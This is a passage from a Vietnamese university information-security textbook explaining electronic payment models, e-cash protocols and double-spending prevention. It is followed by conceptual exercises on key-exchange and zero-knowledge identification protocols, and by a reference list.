Nếu như lấy sự chênh lệch khác biệt giữa hai thời điểm (1) thời điểm bên trả tiền trao chứng từ ủy nhiệm cho bên được trả và (2) thời điểm bên trả tiền thực sự xuất tiền khỏi tài khoản của mình – làm tiêu chí phân biệt thì các phương thức thanh toán điện tử có thể được phân loại theo các mô hình chính như sau: Mô hình trả sau (khi thời điểm
(1) xảy ra trước thời điểm (2)) và Mô hình trả trước (khi thời điểm (2) xảy ra trước thời điểm (1)).
10.6.3 Mô hình trả sau (Pay - now / Pay - later)
Với mô hình này, sự kiện tiền thực sự được rút ra khỏi tài khoản bên mua để chuyển sang bên bán là xảy ra ngay trong (paynow) hoặc sau (paylater) giao dịch mua bán. Hoạt động của hệ thống dựa trên nguyên tắc tín dụng (credit), trong đó bên mua sẽ trả cho bên bán một chứng từ tín dụng (credit crendential) nào đó có tác dụng giống như cheque. Người bán có hai cách lựa chọn: chấp nhận giá trị thay thế của tín dụng đó và chỉ liên lạc chuyển khoản với ngân hàng của mình sau này (pay-later), hay là, liên lạc với ngân hàng của mình trong quá trình mua bán, việc chuyển khoản xảy ra ngay trong giao dịch (pay-now).
Với pha chuyển khoản (clearing process) thì người được thanh toán sẽ nêu yêu cầu chuyển khoản với nhà băng đại diện (acquirer) để nó liên lạc với ngân hàng đại diện của người thanh toán, thực hiện kiểm tra / chấp nhận chứng từ tín dụng, khi đó việc chuyển tiền thực sự (actual fund transfer) sẽ diễn ra giữa tài khoản của người thanh toán và được thanh toán. Kết thúc quá trình này, nhà băng đại diện của bên thanh toán sẽ gửi một thông báo lưu ý sự kiện chuyển khoản đó cho khách hàng của mình
(notification). Mô hình thanh toán theo kiểu trả sau mô phỏng phương thức thanh toán bằng séc nên thường được gọi là mô hình phỏng séc (cheque-like model).
Tất nhiên pha chuyển tiền thực sự này nếu được làm ngay trong giao dịch thì an toàn nhất (pay-now), tuy nhiên như vậy tốc độ xử lý giao dịch sẽ chậm, chi phí truyền tin và xử lý trực tuyến (on-line) trên các máy chủ ở các nhà băng sẽ cao, vì vậy mô hình pay-later vẫn được ưu tiên sử dụng khi số tiền thanh toán là không lớn.
Chứng từ tín dụng được đề cập ở mô hình này, do người thanh toán tạo ra, dựa trên những thông tin riêng về tên tuổi, số tài khoản và có thể là cả tình trạng tài khoản
Người mua Người bán
Thông báo
lưu ý
Chứng từ tín
dụng
Chuyển khoản
Ngân hàng đại
diện người mua
Ngân hàng đại
diện người bán
Chuyển tiền mặt
thực sự


![is-textbook trang 218](../assets/is-textbook/p0218.webp)


## Trang 219
<a id="p219"></a>

Cơ sở An toàn Thông tin – 2014
218 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
(khả năng thanh toán được) của người thanh toán. Một ví dụ điển hình về mô hình này là các hệ thống thanh toán bằng thẻ tín dụng đang được sử dụng rộng rãi (credit card system). Nếu như người thanh toán cố tình lừa dối, thực hiện thanh toán khi không có khả năng thì anh ta sẽ bị các ngân hàng loại ra, doanh nghiệp của anh ta sẽ không thể tồn tại lâu dài. Hệ thống đó được đảm bảo bằng việc mỗi khách hàng phải chăm lo cho uy tín xã hội của mình.
10.6.4 Mô hình trả trước.
Trong mô hình này, khách hàng (customer) sẽ liên hệ với ngân hàng (hay một công ty môi giới - broker) để có được một chứng từ do nhà băng phát hành (chứng từ hay đồng tiền số này mang dấu ấn (token) của nhà băng), được đảm bảo bởi nhà băng và do đó có thể dùng để thanh toán ở bất cứ nơi nào đã có xác lập hệ thống thanh toán với nhà băng này.
Trong pha giao dịch này (withdrawal), để đổi lấy chứng từ nhà băng, tài khoản của khách hàng sẽ bị triết khấu đi tương ứng với giá trị của chứng từ đó. Như vậy khách hàng đã thực sự trả tiền trước khi có thể sử dụng được chứng từ này để mua hàng và thanh toán ở một nơi nào đó. Vì thế mô hình này được gọi là mô hình trả trước
(prepaid). Chứng từ ở đây không phải do khách hàng tạo ra, không phải để dành cho một vụ mua bán cụ thể, mà do nhà băng phát hành có thể dùng vào mọi mục đích thanh toán, vì thế nó giống như tiền mặt và do đó mô hình còn được gọi là mô hình phỏng tiền mặt (cash-like model).
Khi khách hàng đến một cửa hàng nào đó (shop) mua hàng và thanh toán bằng chứng từ tiền mặt này, cửa hàng sẽ tiến hành kiểm tra tính hợp lệ của chứng từ dựa trên những thông tin đặc biệt do nhà băng tạo trên đó. Sau đó cửa hàng có thể chọn một trong hai cách: (1) liên hệ với nhà băng để chuyển vào tài khoản của mình ngay trước khi chấp nhận giao hàng (deposit-now); (2) chấp nhận và chỉ liên hệ chuyển tiền sau vào thời gian thích hợp (deposit later). Một trường hợp riêng phổ biến của mô hình phỏng tiền mặt là mô hình tiền mặt điện tử hay tiền điện tử (electronic cash)
Ngân hàng đại diện
người bán
Người mua Người bán
Rút tiền
Thanh toán
Gửi tiền
Ngân hàng đại diện
người mua
Chuyển tiền mặt thực
sự


![is-textbook trang 219](../assets/is-textbook/p0219.webp)


## Trang 220
<a id="p220"></a>

Cơ sở An toàn Thông tin – 2014
219 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Hình 10.3: Mô hình thanh toán điện tử phỏng tiền mặt
10.6.5 Sơ lược về mô hình tiền mặt điện tử (Electronic Cash)
Mô hình, các bên tham gia và giao thức
Hạ tầng thanh toán. Giống như tiền mặt, tiền điện tử cũng có giá trị tiêu dùng được xã hội công nhận. Để tham gia vào hệ thống thanh toán điện tử người sử dụng phải dựa trên một hạ tầng thanh toán đã có, bởi anh ta phải trả tiền để mua tiền điện tử như bất kỳ một mặt hàng hay sử dụng dịch vụ nào khác. Vì vậy, ta có thể coi người sử dụng đã đăng ký tài khoản trong ngân hàng, nơi có nhiệm vụ phát hành tiền điện tử.
Giao thức rút tiền. Để có được và tiến hành giao dịch bằng tiền điện tử, người sử dụng phải rút tiền từ tài khoản của mình trong ngân hàng dưới dạng tiền điện tử.
Quá trình rút tiền này thực hiện bằng giao thức rút tiền với các bên tham gia là ngân hàng và người sử dụng.
Giao thức thanh toán. Người sử dụng dùng số tiền điện tử này để thanh toán trong các giao dịch với các nhà cung cấp (chấp nhận thanh toán bằng tiền điện tử do ngân hàng của người sử dụng phát hành) qua giao thức thanh toán.
Giao thức gửi tiền. Cuối cùng, kết thúc vòng luân chuyển của đồng tiền số, nhà cung cấp gửi số tiền nhận được từ người sử dụng vào tài khoản của mình. Việc gửi tiền vào tài khoản được thực hiện theo định kỳ (ví dụ: cuối ngày). Trong mô hình thanh toán, quá trình gửi tiền trên được gọi là giao thức gửi tiền. Tuỳ theo từng mô hình cụ thể mà đồng tiền do nhà cung cấp sở hữu có thể có giá trị thanh toán tiếp hay không, với mô hình không chấp nhận thanh toán tiếp, nhà cung cấp buộc phải gửi những đồng tiền này vào tài khoản của mình trước thời điểm hết hạn sử dụng của chúng.
Hình 10.4: Vòng quay của đồng tiền số
Người sử dụng
Ngân hàng
Nhà cung cấp
Giao thức
Rút tiền
Giao thứcThanh toán
Giao thức Gửi
tiền


![is-textbook trang 220](../assets/is-textbook/p0220.webp)


## Trang 221
<a id="p221"></a>

Cơ sở An toàn Thông tin – 2014
220 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Gian lận double-spending
Gian lận. Khác với các phương tiện thanh toán khác (tiền mặt, séc), người ta dễ dàng sao chép tiền điện tử, bởi chúng chỉ là các giá trị số (bits) thông thường trong máy tính. Kẻ gian lận có thể lợi dụng đặc điểm này bằng cách cố tình sử dụng các phiên bản của cùng một đồng tiền điện tử trong các giao dịch thanh toán khác nhau, hiện tượng gian lận này thường được gọi là gian lận double-spending. Vì vậy, trong quá trình thanh toán người ta luôn cần có thủ tục kiểm tra tính hợp lệ của đồng tiền số, bao gồm cấu trúc đồng tiền và hiệu lực thanh toán hiện thời của chúng (đồng tiền đã được tiêu lần nào chưa).
Thủ tục chống gian lận. Để ngăn chặn gian lận double-spending, trong hệ thống luôn có thủ tục kiểm tra tính hợp lệ của đồng tiền số, thủ tục này chia làm hai pha: pha kiểm tra cấu trúc của đồng tiền và pha kiểm tra số lần tiêu của đồng tiền, thường được đặt tương ứng trong giao thức thanh toán và giao thức gửi tiền. Trong mô hình thanh toán, thủ tục kiểm tra trên mang tên thủ tục chống gian lận. Từ việc phát hiện ra sự gian lận, ngân hàng sẽ quyết định chấp nhận giá trị chỉ một trong các đồng tiền đó và hơn nữa tiến hành các biện pháp xử lý khác nếu cần, ví dụ nêu định danh của kẻ gian lận trên phương tiện công cộng, đưa kẻ gian lận vào sổ theo dõi, hoặc tước bỏ khả năng thanh toán của chúng.
Hình thức và ý nghĩa của đồng tiền số. Đồng tiền số bắt đầu vòng đời của mình từ giao thức rút tiền. Sau giao dịch này, người sử dụng sở hữu một số đồng tiền số và hệ thống đảm bảo cho họ giá trị thanh toán của các đồng tiền số này. Giá trị thanh toán của các đồng tiền số thể hiện ở chỗ người sử dụng sẽ thuyết phục được người bán chấp nhận chúng và thông thường chữ ký của ngân hàng trên đồng tiền số là cơ sở để người bán chấp nhận. Kết thúc giao thức thanh toán, nhà cung cấp nhận được các đồng tiền số của người sử dụng và tin tưởng rằng họ có thể gửi các đồng tiền này vào tài khoản của họ trong ngân hàng bằng giao thức gửi tiền. Tóm lại, tại từng bên tham gia, đồng tiền số có những ý nghĩa khác nhau và vì vậy khác với tiền mặt, hình thức và cấu trúc của đồng tiền mà nhà cung cấp nhận được so với đồng tiền trong ví (điện tử) người sử dụng không nhất thiết phải giống nhau.
Kiểm tra trực tuyến (on-line) và ngoại tuyến (off-line)
Kiểm tra tính hợp lệ của đồng tiền số. Trong giao thức thanh toán của mô hình tiền điện tử, nhà cung cấp cần kiểm tra tính hợp lệ của đồng tiền số nhận được từ người sử dụng trước khi trả lại hàng. Việc kiểm tra này có thể cần sự có mặt của ngân hàng hoặc không. Nếu sự tham gia của ngân hàng ở đây là cần thiết (kiểm tra trực tuyến) thì ngân hàng sẽ trở thành điểm xử lý tập trung. Điều này có nguy cơ dẫn tới bùng nổ chi phí tính toán và truyền thông của ngân hàng, hậu quả là có thể có những giao dịch buộc phải huỷ bỏ do thời gian chờ đợi quá lâu (time-out) hay người mua phải chịu một phí tổn nào đó cho việc thực hiện giao dịch (ví dụ: phí tổn cho một giao dịch dùng thẻ tín dụng là 25c). Bởi vậy, thủ tục kiểm tra tính hợp lệ của đồng tiền số thường được chia làm hai pha và nhà cung cấp chỉ có trách nhiệm kiểm tra cấu trúc của đồng tiền số còn


## Trang 222
<a id="p222"></a>

Cơ sở An toàn Thông tin – 2014
221 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội pha kiểm tra số lần tiêu của đồng tiền do ngân hàng đảm nhiệm được đặt ở chế độ ngoại tuyến.
Kiểm tra trực tuyến và ngoại tuyến. Khả năng kiểm tra ngoại tuyến của ngân hàng giúp cho hệ thống khỏi bị quá tải khi số phiên giao dịch xảy ra đồng thời quá lớn.
Tuy nhiên, đối với các phiên giao dịch có giá trị lớn và bên bán (bên mua) không chấp nhận mạo hiểm (trong thanh toán điện tử bao giờ một trong hai bên tham gia có khoảng thời gian chiếm ưu thế tạm thời, đó là khi bên mua đã nhận được mặt hàng mà chưa trả tiền hoặc bên bán đã nhận được tiền mà chưa đưa hàng), hệ thống cần hỗ trợ khả năng kiểm tra trực tuyến, tránh gian lận từ phía người mua (người bán).


## Trang 223
<a id="p223"></a>

Cơ sở An toàn Thông tin – 2014
222 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
CÂU HỎI VÀ BÀI TẬP
1. Tại sao nói giao thức Needham-Schoeder là kết hợp của hai yếu tố trao chuyển khóa và xác thực? Có phải mọi bên đều xác thực được lẫn nhau ở đây không?
2. Trong tấn công kẻ-ngồi-giữa đối với giao thức Diffie-Hellman cơ bản, kẻ tấn công
C có thể thực hiện cách nào để sau đó có thể thu được kết quả như mô tả dưới đây?
“Như vậy A cứ tưởng là mình đã thiết lập đựoc khoá chung là 1 ac
α với B mà thực ra là với
C, cũng như B cứ tưởng là mình đã thiết lập được khoá chung là 2 ac
α với A mà thực ra là
với C. C sẽ chơi trò đóng giả như sau: Khi nào A nói một câu với B, bằng cách mã theo
1
ac
α thì tất nhiên câu nói đó không đến tai B mà lại đến tai C, C sẽ dùng khoá 1 ac
α để giải
mã rồi lại dùng 2
ac
α để mã lại và gửi lên cho B. Như vậy câu nói của A cho B vẫn đến tai
B nhưng C nghe trộm mất. Ngược lại từ B về A cũng vậy. Hai bên A và B cứ tưởng đang nói truyện “thầm” vào tai nhau, kỳ tình C nghe được hết mà hơn nữa chính C đã gửi câu nói của người này đến tai người kia.”
3. Điểm yếu trên có thể khắc phục thông qua việc sử dụng các hàm tạo chữ ký riêng biệt. Hãy xem và phân tích, đánh giá sơ đồ sau:
A→ B: αa
B chọn một số ngẫu nhiên b và tính k=αab
B→ A: αb
, Ek(SB(αa
, αb
))
A tính k=αab và giải mã Ek(SB(αa
, αb)) và kiểm định αa
A → B: Ek(SA(αa
, αb
))
4. Trong bước 4 của giao thức PPP, điều kiện kiểm tra mà V thực hiện có thể mô tả đơn giản là kiểm tra xem z= y*cb . Tại sao vậy?
5. Có thể nói giao thức này được thiết kế dựa trên một tính chất có thể gọi là Nhân tính của RSA. Hãy giải thích nhận xét trên.
6. Hãy lập luận và tính chính xác xác suất thành công của Mallory khi Viktor lặp k lần thủ tục thách thức 4 bước.
7. Bản mô tả tiếng Anh sau đây là giao thức có tên gọi “Fiat-Shamir Identification”.
Hãy tìm hiểu và cho biết mục đích và ý nghĩa, sau đó đưa ra các phân tích chi tiết.
One-time setup:
- Trusted center published modulus n=pq, but keeps p and q secret
- Alice selects a secret prime s comprime to n, computes v=s2 mod n, and registers v with the trusted center as its public key
Protocol messages:
- A → B: x = r2 mod n
- B → A: e from {0, 1}


## Trang 224
<a id="p224"></a>

Cơ sở An toàn Thông tin – 2014
223 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
- A → B: y = rse mod n
8. Giao thức ở bài tập trên được xây dựng dựa vào một bài toán được công nhận NP- khó. Hãy phát biểu bài toán trên.
9. Alice là chủ nhân của một hệ khóa công khai và muốn chứng minh mình là chủ nhân đích thực (tức là chủ nhân của cặp khóa mà thành phân công khai thì nằm trong chứng chỉ gắn liền với tên Alice) mà không làm lộ thông tin thông qua giao thức dưới đây. Hãy lập luận đánh giá xem giao thức này có thực sự là ZKP.
1. If the prover claims to be A, the verifier chooses a random message M, and sends the ciphertext
C = PA
(M) to the prover.
2. The prover decrypts C using SA
(A‟s secret key) and sends the result M‟ to the verifier.
3. The verifier accepts the identity of the prover if and only if M‟ = M.
10. Phân tích sự khác nhau của vấn đề chống gian lận double-spending trong hai chế độ kiểm tra trực tuyến và ngoại tuyến.


## Trang 225
<a id="p225"></a>

Cơ sở An toàn Thông tin – 2014
224 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Tài liệu tham khảo
SÁCH THAM KHẢO CHÍNH
[S1] Matt Bishop. Introduction to Computer Security. Addison-Wesley, 2004. ISBN
978-0321247445
[S2] William Stallings. Cryptography And Network Security: Principles and Practices.
Prentice Hall, 2005. ISBN 978-0131873162
[S3] Charles P.Pfleeger. Security in Computing, 2006. Prentice Hall. ISBN 978-
0132390774
[S4] Bruce Schneier. Applied Cryptography. Wiley, 1996. ISBN 978-0471117094
[S5] Richard Bejtlich. The Tao of Nework Secyrity Monitoring. Addison-Wesley.
ISBN 978-0321246776
[S6] Dafydd Stuttard and Marcus Pinto. The Web Application Hacker‟s Handbook.
Wiley. ISBN 978-0470170779.
[S7] William Stallings. Network security essientials: Applications and standards. 4rd edition, Prentice Hall, 2011.
CÁC TÀI LIỆU KHÁC
[1]. Avi Kak, Lecture notes on “Computer and network security”, Purdue
Univerity, 2013.
[2]. C. Anley. Advanced SQL Injection in SQL Server Applications. An
NGSSoftware Insight Security Research (NISR) publication, 2002. URL:
http://www.nextgenss.com/papers/advanced sql injection.pdf.
[3]. C. Brabrand, A. Møller, M. Ricky, and M. I. Schwartzbach. Powerforms:
Declarative client-side form field validation. World Wide Web, 3(4), 2000.
[4]. Chris Anley, Advanced SQL Injection In SQL Server Application – 2002
[5]. Christopher Kruegel and Giovanni Vigna. Anomaly Detection of Web-based
Attacks. In 10th ACM Conference on Computer and Communication Security
(CCS-03) Washington, DC, USA, October 27-31, pages 251 – 261,(2003).
[6]. D. Dean and D. Wagner. Intrusion detection via static analysis. In Proceedings of the IEEE Symposium on Research in Security and Privacy, Oakland, CA,
May 2001. IEEE Computer Society, Technical Committee on Security and


## Trang 226
<a id="p226"></a>

Cơ sở An toàn Thông tin – 2014
225 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Privacy, IEEE Computer Society Press.
[7]. Fangqi Sun, Liang Xu, Zhengdong Su: Client-Side Detection of XSS Worms by Monitoring Payload Propagation. Proceeding of ESORICS 2009, Saint
Malo, France, (2009).
[8]. G.A. Di Lucca, A.R. Fasolino, M. Mastroianni, and P. Tramontana. Identifying
Cross Site Scripting Vulnerabilities in Web Applications. In Sixth IEEE
International Workshop on Web Site Evolution (WSE‟04), pages 71 – 80,
(2004).
[9]. Gary Wassermann and Zhendong Su, “Static Detection of Cross-Site Scripting
Vulnerabilities”. In Proceedings of ICSE 2008, Leipzig, Germany, 2008.
[10]. Gary Wassermann, Dachuan Yu, Ajay Chander, Dinakar Dhurjati, Hiroshi
Inamura, and Zhendong Su, “Dynamic Test Input Generation for Web
Applications”. In Proceedings of ISSTA 2008, Seattle, WA, 2008.
[11]. Gary Wassermann, Zhendong Su, “Sound and Precise Analysis of Web
Applications for Injection Vulnerabilities”. In Proceedings of PLDI 2007, San
Diego, CA, 2007.
[12]. Global Security Report 2011 – Trustwave – p32,
[13]. Livshits, B., Cui, W.: Spectator: detection and containment of JavaScript worms. In:USENIX 2008 Annual Technical Conference on Annual Technical
Conference, pp. 335–348. USENIX Association (2008).
[14]. The Essence of Command Injection Attacks in Web Applications, Zhendong
Su, Gary Wassermann, University of California, Davis, USA
[15]. Web Hacking Incident Database Report 2011
[16]. Y.Minamide.Static approximation of dynamically generated web pages. In
Proceedings of the 14th International World Wide Web Conference,2005.
[17]. Zhendong Su and Gary Wassermann, “The Essence of Command Injection
Attacks in Web Applications”, In Proceedings of POPL'06, Charleston, South
Carolina, 2006
